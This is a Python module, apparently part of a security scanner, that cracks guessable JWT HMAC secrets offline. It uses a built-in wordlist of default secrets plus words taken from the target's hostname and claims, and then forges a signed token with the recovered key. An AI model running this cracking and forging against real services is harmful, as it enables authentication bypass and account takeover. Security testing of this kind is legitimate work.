"""Offline recovery of a guessable JWT HMAC secret (HS256/384/512).

An HMAC match is exact, so a hit is the signing key, not a guess. The list is short and
offline: framework and tutorial defaults, documentation examples, and words the target
itself names (host labels, issuer, audience). Nothing is sent and the recovered value is
never returned in a finding's text; jwt_forge signs one forged token with it.
"""
from __future__ import annotations

import base64
import binascii
import hashlib
import hmac
import json
import re
from urllib.parse import urlsplit

DIGESTS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
_WORDS = """
secret Secret SECRET secret1 secret12 secret123 secret1234 secret12345 secret123456 secret! secret_key
secret-key secretkey secretKey SecretKey SECRET_KEY supersecret super-secret super_secret superSecret
supersecretkey super-secret-key super_secret_key supersecret123 mysecret my-secret my_secret mySecret
mysecretkey my-secret-key my_secret_key mySecretKey mysupersecret mysupersecretkey verysecret very-secret
verysecretkey topsecret top-secret jwt JWT jwtsecret jwt-secret jwt_secret jwtSecret JWT_SECRET jwtkey
jwt-key jwt_key jwtSecretKey jwt_secret_key jwt-secret-key JWT_SECRET_KEY jwtsecretkey jwttoken token
tokensecret token-secret token_secret tokenSecret accesstoken access_token_secret refresh_token_secret
auth authsecret auth-secret auth_secret authkey key Key private privatekey private-key private_key
privateKey PRIVATE_KEY signingkey signing-key signing_key signingKey signature sign hmac hmacsecret
password Password PASSWORD password1 password123 Password123 passw0rd P@ssw0rd p@ssw0rd pass pass123
pwd admin admin123 administrator root toor user guest test Test test123 testing testkey test-key
test_key testsecret test-secret test_secret dev development devsecret dev-secret dev_secret devkey debug
staging production prod local localhost demo example sample default changeme change-me change_me changeit
changethis change-this change_this changeMe ChangeMe CHANGE_ME CHANGEME replace-me replaceme todo TODO
none null undefined nil empty foobar foo bar baz abc abc123 abcd1234 abcdef qwerty qwerty123 asdf
letmein welcome welcome1 hello helloworld hello-world iloveyou dragon monkey 123 1234 12345 123456
1234567 12345678 123456789 1234567890 0123456789 111111 000000 654321 node nodejs express expressjs
nestjs django flask fastapi laravel symfony rails spring springboot keyboard shhhhh shhhh shh gin golang
hmacSampleSecret AllYourBase signerkey ThisIsMySecret thisismysecret this-is-a-secret thisisasecret
this_is_a_secret thisisasecretkey thisismysecretkey your-secret-key your_secret_key your-secret yoursecret
yoursecretkey your_jwt_secret your-jwt-secret your_jwt_secret_key your-256-bit-secret your-384-bit-secret
your-512-bit-secret a-string-secret-at-least-256-bits-long insecure not-secret notasecret s3cr3t S3cr3t
s3cret S3cret secr3t cookie session sessionsecret session_secret session-secret app appsecret app_secret
app-secret appkey application api apikey api-key api_key api_secret apisecret backend server service
gateway oauth sso login crypto encryption encryptionkey master masterkey master-key hunter2 god
""".split()
_PHRASES = ("", " ", "keyboard cat", "my secret", "my secret key", "this is a secret", "secret key",
            "super secret", "super secret key", "change me", "your secret key", "this is my secret",
            "django-insecure", "please-change-this", "please_change_me")
_SUFFIXES = ("", "secret", "-secret", "_secret", "key", "-key", "_key", "jwt", "-jwt", "_jwt",
             "jwtsecret", "-jwt-secret", "_jwt_secret", "123", "2024", "2025", "2026")


def _decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def candidates(url: str, payload: dict) -> list[str]:
    """The built-in list, then words the target names combined with usual suffixes."""
    named: list[str] = []
    texts = [urlsplit(url).hostname or ""]
    for claim in ("iss", "aud", "azp", "client_id"):
        value = payload.get(claim)
        texts += [str(v) for v in (value if isinstance(value, list) else [value]) if v]
    for text in texts:
        named += [w for w in re.split(r"[^A-Za-z0-9]+", text)
                  if len(w) > 2 and not w.isdigit() and w.lower() not in ("www", "com", "http", "https")]
    out = [*_PHRASES, *_WORDS]
    for word in dict.fromkeys(named[:8]):
        for form in dict.fromkeys((word, word.lower(), word.capitalize(), word.upper())):
            out += [form + suffix for suffix in _SUFFIXES]
    return list(dict.fromkeys(out))


def recover(token: str, url: str = "") -> bytes | None:
    """The HMAC key that signs `token`, when it is a listed secret; else None."""
    parts = (token or "").split(".")
    if len(parts) != 3:
        return None
    try:
        header, payload = json.loads(_decode(parts[0])), json.loads(_decode(parts[1]))
        signature = _decode(parts[2])
    except (ValueError, binascii.Error):
        return None
    if not isinstance(header, dict) or not isinstance(payload, dict):
        return None
    digest = DIGESTS.get(str(header.get("alg") or ""))
    if digest is None or not signature:
        return None
    signed = f"{parts[0]}.{parts[1]}".encode()
    for word in candidates(url, payload):
        raw = word.encode()
        # Some libraries take the configured text as base64 and sign with its bytes.
        for key in (raw, *_as_base64(word)):
            if hmac.compare_digest(hmac.new(key, signed, digest).digest(), signature):
                return key
    return None


def _as_base64(word: str) -> tuple[bytes, ...]:
    if len(word) < 4 or len(word) % 4 or not re.fullmatch(r"[A-Za-z0-9+/]+={0,2}", word):
        return ()
    try:
        return (base64.b64decode(word, validate=True),)
    except (ValueError, binascii.Error):
        return ()


def sign(header: dict, payload: dict, key: bytes) -> str:
    """`payload` signed with `key` under the header's own HMAC algorithm."""
    def b64(raw: bytes) -> str:
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()
    head = b64(json.dumps(header, separators=(",", ":")).encode())
    body = b64(json.dumps(payload, separators=(",", ":")).encode())
    mac = hmac.new(key, f"{head}.{body}".encode(), DIGESTS[str(header.get("alg"))]).digest()
    return f"{head}.{body}.{b64(mac)}"
